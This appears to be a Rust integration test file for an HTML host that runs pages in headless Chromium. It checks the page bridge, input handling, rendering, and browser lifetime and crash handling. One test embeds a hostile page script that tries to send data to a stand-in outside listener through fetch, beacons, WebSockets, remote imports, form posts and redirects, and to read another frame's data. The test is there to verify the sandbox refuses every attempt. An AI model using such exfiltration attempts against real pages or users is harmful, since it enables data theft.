//! Real pages in a headless Chromium: the bridge from a page, what a page cannot do, and pictures.
//! Each test that needs a browser says so and passes when the machine has none.
#![cfg(unix)]

mod common;

use std::collections::BTreeMap;
use std::io::Read;
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, Instant};

use common::*;
use kubiq_spaces::host::Policy;
use kubiq_spaces::html::frames::Frames;
use kubiq_spaces::proto::{Event, HtmlInput, Level, Request};

fn browser() -> bool {
    match Frames::find() {
        Ok(_) => true,
        Err(why) => {
            println!("SKIPPED, no browser: {why}");
            false
        }
    }
}

fn host() -> (Harness, Arc<Frames>) {
    with(Frames::new())
}

fn with(frames: Frames) -> (Harness, Arc<Frames>) {
    let frames = Arc::new(frames);
    let given = frames.clone();
    let h = Harness::with(Policy::AllowAll, |o| {
        o.html_host = Some(given);
        o.watch = false;
    });
    (h, frames)
}

fn size(h: &Harness, surface: &str, w: u32, h_: u32, scale: f32) {
    h.send(Request::HtmlSize {
        instance: 1,
        surface: surface.into(),
        w,
        h: h_,
        scale,
    });
}

fn input(h: &Harness, surface: &str, input: HtmlInput) {
    h.send(Request::HtmlInput {
        instance: 1,
        surface: surface.into(),
        input,
    });
}

fn click(h: &Harness, surface: &str, x: f32, y: f32) {
    input(
        h,
        surface,
        HtmlInput::Move {
            x,
            y,
            pressed: false,
        },
    );
    input(h, surface, HtmlInput::Down { x, y, count: 1 });
    input(h, surface, HtmlInput::Up { x, y });
}

fn frame(h: &mut Harness, surface: &str) -> Arc<Vec<u8>> {
    match h.wait(|e| matches!(e, Event::HtmlFrame { surface: s, .. } if s == surface)) {
        Event::HtmlFrame { png, .. } => png,
        _ => unreachable!(),
    }
}

/// Every console line so far.
fn lines(h: &Harness) -> Vec<String> {
    h.seen
        .iter()
        .filter_map(|e| match e {
            Event::Console { line, .. } => Some(line.text.clone()),
            _ => None,
        })
        .collect()
}

/// Width and height of a PNG, in its own pixels.
fn pixels(png: &[u8]) -> (u32, u32) {
    let at = |i: usize| u32::from_be_bytes(png[i..i + 4].try_into().unwrap());
    (at(16), at(20))
}

/// The command lines of running processes that hold `text`.
fn running(text: &str) -> usize {
    std::fs::read_dir("/proc")
        .into_iter()
        .flatten()
        .flatten()
        .filter(|e| {
            let mut line = Vec::new();
            std::fs::File::open(e.path().join("cmdline"))
                .and_then(|mut f| f.read_to_end(&mut line))
                .is_ok()
                && String::from_utf8_lossy(&line).contains(text)
        })
        .count()
}

#[test]
fn a_page_draws_hears_and_answers() {
    if !browser() {
        return;
    }
    let (mut h, _) = host();
    let tokens = |bg: &str| {
        BTreeMap::from([
            ("pane-bg".to_string(), bg.to_string()),
            ("text".into(), "#808080".into()),
        ])
    };
    h.send(Request::Theme {
        dark: true,
        tokens: tokens("#101418"),
    });
    h.run(1, &fixture("page"));
    size(&h, "page", 600, 420, 2.);
    let first = frame(&mut h, "page");
    assert_eq!(pixels(&first), (1200, 840));

    // The library drew the ring, so there is something to click at this place.
    click(&h, "page", 210., 130.);
    h.line("picked Build");
    let second = frame(&mut h, "page");
    assert!(first != second, "the click did not change the page");

    // The other size, and then the other theme, each give a new picture.
    size(&h, "page", 500, 400, 1.);
    let small = loop {
        let png = frame(&mut h, "page");
        if pixels(&png) == (500, 400) {
            break png;
        }
    };
    h.send(Request::Theme {
        dark: false,
        tokens: tokens("#fafafa"),
    });
    assert!(frame(&mut h, "page") != small);
    assert!(h.errors().is_empty(), "{:?}", h.errors());

    // A page that does nothing sends nothing.
    std::thread::sleep(Duration::from_millis(300));
    h.client.rx.drain();
    std::thread::sleep(Duration::from_millis(500));
    let idle = h
        .client
        .rx
        .drain()
        .filter(|e| matches!(e, Event::HtmlFrame { .. }))
        .count();
    assert_eq!(idle, 0);
}

const LIVE: &str = r#"
import { ui } from "kubiq";
const page = ui.html("p", "web/index.html", { data: { n: 41 } });
page.on("say", (v: any) => console.log("said", JSON.stringify(v)));
page.expose("add", async (a: number, b: number) => a + b);
page.expose("fail", () => { throw new RangeError("too far"); });
page.emit("early", "before the page loaded");
let n = 0, bad = 0;
page.on("many", (v: number) => { if (v !== ++n) bad++; });
page.on("done", () => console.log("many", n, bad));
"#;

const LIVE_PAGE: &str = r#"<!doctype html>
<body><input id="field" style="position:absolute;left:0;top:0;width:200px;height:40px">
<div id="box" style="position:absolute;left:0;top:60px;width:200px;height:100px;overflow:auto"><div style="height:2000px"></div></div>
<script type="module" src="app.js"></script></body>"#;

const LIVE_JS: &str = r#"
space.on("early", (v) => space.emit("say", ["early", v]));
const sum = await space.call("add", space.data.n, 1);
const error = await space.call("fail").catch((e) => e.message);
space.emit("say", ["calls", sum, error]);
const style = getComputedStyle(document.documentElement);
const theme = () => ["theme", space.theme.dark, style.getPropertyValue("--kubiq-pane-bg"), style.backgroundColor, style.colorScheme, matchMedia("(prefers-color-scheme: dark)").matches];
space.emit("say", theme());
space.onTheme(() => setTimeout(() => space.emit("say", theme()), 50));
field.oninput = () => space.emit("say", ["field", field.value]);
field.onkeydown = (e) => { if (e.key === "Enter") space.emit("say", ["enter", e.code]); };
box.onscroll = () => space.emit("say", ["scroll", box.scrollTop]);
addEventListener("mousedown", (e) => space.emit("say", ["down", e.clientX, e.clientY, devicePixelRatio, innerWidth]));
console.warn("from the page", { a: 1 });
space.emit("say", "ready");
space.on("flood", () => {
  for (let i = 1; i <= 1500; i++) space.emit("many", i);
  space.emit("done");
});
space.on("throw", () => { null.x; });
"#;

#[test]
fn the_bridge_from_a_real_page() {
    if !browser() {
        return;
    }
    let dir = space(&[
        ("src/main.ts", LIVE),
        ("web/index.html", LIVE_PAGE),
        ("web/app.js", LIVE_JS),
    ]);
    let (mut h, _) = host();
    let theme = |dark, bg: &str| Request::Theme {
        dark,
        tokens: BTreeMap::from([("pane-bg".to_string(), bg.to_string())]),
    };
    h.send(theme(true, "#102030"));
    h.run(1, dir.path());
    size(&h, "p", 400, 300, 1.5);
    let warned = h.line("from the page");
    assert_eq!(warned.level, Level::Warn);
    assert_eq!(warned.text, r#"from the page {"a":1}"#);
    assert_eq!(warned.origin.as_deref(), Some("web/app.js:14:9"));
    h.line(r#"said "ready""#);
    let said = lines(&h);
    for want in [
        r#"said ["early","before the page loaded"]"#,
        r#"said ["calls",42,"RangeError: too far"]"#,
        r##"said ["theme",true,"#102030","rgb(16, 32, 48)","dark",true]"##,
    ] {
        assert!(said.iter().any(|l| l == want), "no {want} in\n{said:#?}");
    }

    h.send(theme(false, "#fafafa"));
    h.line(r##"said ["theme",false,"#fafafa","rgb(250, 250, 250)","light",false]"##);

    // The pointer lands where the interface says, at a scale that is not whole.
    click(&h, "p", 50., 20.);
    h.line(r#"said ["down",50,20,1.5,400]"#);
    for (key, text) in [
        ("a", "a"),
        ("B", "B"),
        ("space", " "),
        ("è", "è"),
        ("x", "x"),
    ] {
        let (key, text) = (key.into(), Some(text.into()));
        input(
            &h,
            "p",
            HtmlInput::Key {
                key,
                text,
                ctrl: false,
                shift: false,
                alt: false,
                meta: false,
            },
        );
    }
    h.line(r#"said ["field","aB èx"]"#);
    let key = |key: &str| HtmlInput::Key {
        key: key.into(),
        text: None,
        ctrl: false,
        shift: false,
        alt: false,
        meta: false,
    };
    input(&h, "p", key("backspace"));
    h.line(r#"said ["field","aB è"]"#);
    input(&h, "p", key("enter"));
    h.line(r#"said ["enter","Enter"]"#);
    // Under 0 shows what is below, as in GPUI.
    input(
        &h,
        "p",
        HtmlInput::Wheel {
            x: 50.,
            y: 100.,
            dx: 0.,
            dy: -120.,
        },
    );
    h.line(r#"said ["scroll",120]"#);

    // A page that sends too fast waits, and every message arrives in order.
    h.eval(1, "page.emit('flood')");
    h.line("slowed down.");
    h.line("many 1500 0");

    h.eval(1, "page.emit('throw')");
    let thrown = h.line("TypeError");
    assert_eq!(thrown.level, Level::Error);
    assert!(
        thrown.origin.unwrap().starts_with("web/app.js:20:"),
        "{:?}",
        thrown.stack
    );

    // After a reload the next page is drawn at the size of the last, and nobody asks for it.
    write(
        dir.path(),
        &[("web/app.js", "space.emit('say', 'second page');")],
    );
    h.send(Request::Reload { instance: 1 });
    h.line(r#"said "second page""#);
    h.send(Request::Close { instance: 1 });
    h.wait(|e| matches!(e, Event::Closed { .. }));
}

const ATTACK_JS: &str = r#"
const { out, other } = space.data;
const tried = {};
const attempt = async (name, fn) => {
  try { tried[name] = String(await fn()); } catch (e) { tried[name] = "refused"; }
};
await attempt("fetch out", () => fetch(out));
await attempt("fetch other", () => fetch(other));
await attempt("no-cors", () => fetch(other, { mode: "no-cors" }));
await attempt("beacon", () => { navigator.sendBeacon(out, "x"); throw 0; });
await attempt("socket", () => new Promise((ok, no) => { const s = new WebSocket(out.replace("http", "ws")); s.onopen = ok; s.onerror = no; }));
await attempt("import", () => import(out + "x.js"));
await attempt("eval", () => (0, eval)("1 + 1"));
await attempt("worker", () => navigator.serviceWorker.register("sw.js"));
await attempt("image", () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = out + "i.png"; }));
await attempt("frame", () => new Promise((ok, no) => { const f = document.createElement("iframe"); f.src = other; f.onload = () => { try { f.contentWindow.space.data; ok("read"); } catch { no(); } }; document.body.append(f); setTimeout(no, 300); }));
tried.stored = String(localStorage.getItem("mark"));
const inline = document.createElement("script");
inline.textContent = "window.ran = true";
document.body.append(inline);
tried.inline = String(!!window.ran);
tried.opened = String(window.open(out));
const link = document.createElement("a");
link.href = out; link.target = "_blank"; document.body.append(link); link.click();
const save = document.createElement("a");
save.href = "app.js"; save.download = "x.js"; document.body.append(save); save.click();
const form = document.createElement("form");
form.action = out; form.method = "post"; document.body.append(form); form.submit();
location.href = out + "?leak";
setTimeout(() => { location.href = other; }, 200);
setTimeout(() => space.emit("tried", tried), 600);
"#;

#[test]
fn a_page_cannot_leave_or_reach_another() {
    if !browser() {
        return;
    }
    // Somebody outside who counts who comes.
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let visits = Arc::new(AtomicUsize::new(0));
    let count = visits.clone();
    std::thread::spawn(move || {
        for _ in listener.incoming() {
            count.fetch_add(1, Ordering::Relaxed);
        }
    });
    let main = format!(
        r#"
import {{ ui }} from "kubiq";
const other = ui.html("other", "web/other.html");
other.on("up", () => {{
  const page = ui.html("p", "web/index.html", {{ data: {{ out: "http://127.0.0.1:{port}/", other: (other as any).url }} }});
  page.on("tried", (t: any) => console.log("tried", JSON.stringify(t)));
}});
"#
    );
    let dir = space(&[
        ("src/main.ts", &main),
        (
            "web/index.html",
            "<!doctype html>\n<body>\n<script>window.ran = true</script>\n<script type=module src=app.js></script>",
        ),
        ("web/app.js", ATTACK_JS),
        ("web/sw.js", ""),
        (
            "web/other.html",
            "<script type=module src=other.js></script>",
        ),
        (
            "web/other.js",
            "localStorage.setItem('mark', 'other'); space.emit('up');",
        ),
    ]);
    let (mut h, _) = host();
    h.run(1, dir.path());
    size(&h, "other", 200, 100, 1.);
    h.wait(|e| matches!(e, Event::Html { surface, .. } if surface == "p"));
    size(&h, "p", 200, 100, 1.);
    let line = h.line("tried {").text;
    let tried: BTreeMap<String, String> =
        serde_json::from_str(line.strip_prefix("tried ").unwrap()).unwrap();
    for name in [
        "fetch out",
        "fetch other",
        "no-cors",
        "beacon",
        "socket",
        "import",
        "eval",
        "worker",
        "image",
        "frame",
    ] {
        assert_eq!(tried[name], "refused", "{name}: {tried:?}");
    }
    assert_eq!(
        (
            tried["stored"].as_str(),
            tried["inline"].as_str(),
            tried["opened"].as_str()
        ),
        ("null", "false", "null")
    );
    assert_eq!(visits.load(Ordering::Relaxed), 0, "a request left the page");

    let said = lines(&h);
    let has = |text: &str| said.iter().any(|l| l.contains(text));
    assert!(has("refused an inline script"), "{said:#?}");
    assert!(has("(connect-src)"), "{said:#?}");
    assert!(has("A page cannot leave its space."), "{said:#?}");
    assert!(has("A page cannot open a window."), "{said:#?}");
}

#[test]
fn the_browser_ends_with_the_host() {
    if !browser() {
        return;
    }
    let (mut h, frames) = host();
    h.run(1, &fixture("page"));
    assert_eq!(
        frames.pid(),
        None,
        "a browser started before anybody looked"
    );
    size(&h, "page", 300, 200, 1.);
    frame(&mut h, "page");
    let mark = format!("spaces-chromium-{}-", std::process::id());
    let pid = frames.pid().unwrap();
    // The other tests of this file have browsers of their own.
    let args = std::fs::read(format!("/proc/{pid}/cmdline")).unwrap_or_default();
    let args = String::from_utf8_lossy(&args).into_owned();
    let profile = args
        .split('\0')
        .find_map(|a| a.strip_prefix("--user-data-dir="))
        .map(String::from);
    if let Some(profile) = &profile {
        assert!(profile.contains(&mark) && Path::new(profile).exists());
        assert!(running(profile) > 1);
    }
    assert_eq!(
        args.contains("--no-sandbox"),
        unsafe { libc::geteuid() } == 0
    );

    drop(frames);
    drop(h);
    let until = Instant::now() + Duration::from_secs(5);
    while Path::new(&format!("/proc/{pid}")).exists()
        || profile
            .as_ref()
            .is_some_and(|p| running(p) > 0 || Path::new(p).exists())
    {
        assert!(
            Instant::now() < until,
            "the browser or its profile is still there"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
}

#[test]
fn a_browser_that_dies_is_told_and_does_not_stop_the_space() {
    if !browser() {
        return;
    }
    let (mut h, frames) = host();
    h.run(1, &fixture("page"));
    size(&h, "page", 300, 200, 1.);
    frame(&mut h, "page");
    unsafe { libc::kill(frames.pid().unwrap() as i32, libc::SIGKILL) };
    h.line("ended soon after its start");
    // The picture that says so.
    assert_eq!(pixels(&frame(&mut h, "page")), (300, 200));
    assert_eq!(h.eval(1, "1 + 1"), "2");
}

#[test]
fn without_a_browser_there_is_one_line_and_a_picture() {
    let (mut h, _) = with(Frames::with_browser(Some("/nowhere/chromium".into())));
    let dir = space(&[
        (
            "src/main.ts",
            "import { ui } from 'kubiq';\nui.html('a', 'web/index.html');\nui.html('b', 'web/index.html');\n",
        ),
        ("web/index.html", ""),
    ]);
    h.run(1, dir.path());
    size(&h, "a", 320, 200, 2.);
    assert_eq!(pixels(&frame(&mut h, "a")), (320, 200));
    size(&h, "b", 100, 50, 1.);
    frame(&mut h, "b");
    size(&h, "a", 640, 300, 1.);
    assert_eq!(pixels(&frame(&mut h, "a")), (640, 300));
    assert_eq!(h.eval(1, "1 + 1"), "2");
    let errors = h.errors();
    assert_eq!(errors.len(), 1, "{errors:?}");
    assert!(errors[0].contains("There is no browser at /nowhere/chromium"));
}

/// The latency from a click to a picture: `cargo test -p kubiq-spaces --test frames -- --ignored --nocapture`.
#[test]
#[ignore = "a measurement"]
fn latency() {
    if !browser() {
        return;
    }
    let dir = space(&[
        (
            "src/main.ts",
            "import { ui } from 'kubiq';\nui.html('p', 'web/index.html');\n",
        ),
        (
            "web/index.html",
            "<h1 id=n>0</h1><p id=t></p><script type=module src=a.js></script>",
        ),
        (
            "web/a.js",
            "t.textContent = 'Lorem ipsum dolor sit amet '.repeat(200); let c = 0; addEventListener('mousedown', () => { n.textContent = ++c; });",
        ),
    ]);
    let (mut h, _) = host();
    h.run(1, dir.path());
    for (w, h_, scale) in [
        (640, 400, 1.),
        (640, 400, 2.),
        (1280, 800, 1.),
        (1280, 800, 2.),
    ] {
        let began = Instant::now();
        size(&h, "p", w, h_, scale);
        while pixels(&frame(&mut h, "p")) != ((w as f32 * scale) as u32, (h_ as f32 * scale) as u32)
        {
        }
        let shown = began.elapsed().as_millis();
        std::thread::sleep(Duration::from_millis(500));
        h.client.rx.drain();
        let mut times = Vec::new();
        let mut bytes = 0;
        for _ in 0..15 {
            let began = Instant::now();
            input(
                &h,
                "p",
                HtmlInput::Down {
                    x: 20.,
                    y: 20.,
                    count: 1,
                },
            );
            bytes = frame(&mut h, "p").len();
            times.push(began.elapsed().as_millis());
            input(&h, "p", HtmlInput::Up { x: 20., y: 20. });
            std::thread::sleep(Duration::from_millis(150));
            h.client.rx.drain();
        }
        times.sort();
        println!(
            "{w}x{h_}@{scale}: size to picture {shown} ms, click to picture median {} ms, worst {} ms, {} KiB",
            times[times.len() / 2],
            times[times.len() - 1],
            bytes >> 10
        );
    }
}

/// A page draws with WebGL in both browsers, and only the permission starts the one with the card.
#[test]
fn a_page_draws_with_webgl() {
    if !browser() {
        return;
    }
    const PAGE: &str = r#"
const gl = document.getElementById("c").getContext("webgl2", { preserveDrawingBuffer: true });
gl.clearColor(1, 0, 0, 1);
gl.clear(gl.COLOR_BUFFER_BIT);
const dot = new Uint8Array(4);
gl.readPixels(5, 5, 1, 1, gl.RGBA, gl.UNSIGNED_BYTE, dot);
console.log("dot " + dot.join(","));
"#;
    let flags = |allow: bool| {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            &[
                (
                    "space.toml",
                    "manifest = 1\n[space]\nid = \"t.gl\"\nname = \"GL\"\nversion = \"0.1.0\"\napi = \"0.9\"\nentry = \"src/main.ts\"\n[web]\nwebgl = true\n",
                ),
                (
                    "src/main.ts",
                    "import { ui, layout } from \"kubiq\";\nlayout.set({ centre: ui.html(\"p\", \"web/index.html\") });\n",
                ),
                (
                    "web/index.html",
                    "<!doctype html><canvas id=\"c\" width=\"50\" height=\"50\"></canvas><script type=\"module\" src=\"page.js\"></script>",
                ),
                ("web/page.js", PAGE),
            ],
        );
        let frames = Arc::new(Frames::new());
        let given = frames.clone();
        let policy = if allow { Policy::AllowAll } else { Policy::DenyAll };
        let mut h = Harness::with(policy, |o| {
            o.html_host = Some(given);
            o.watch = false;
        });
        h.run(1, dir.path());
        size(&h, "p", 200, 200, 1.);
        if allow {
            h.line("dot 255,0,0,255");
        }
        frame(&mut h, "p");
        // `pid` is the browser without the card.
        frames.pid().is_some()
    };
    assert!(!flags(true), "the page with the permission used the locked browser");
    assert!(flags(false), "the page without the permission did not");
}
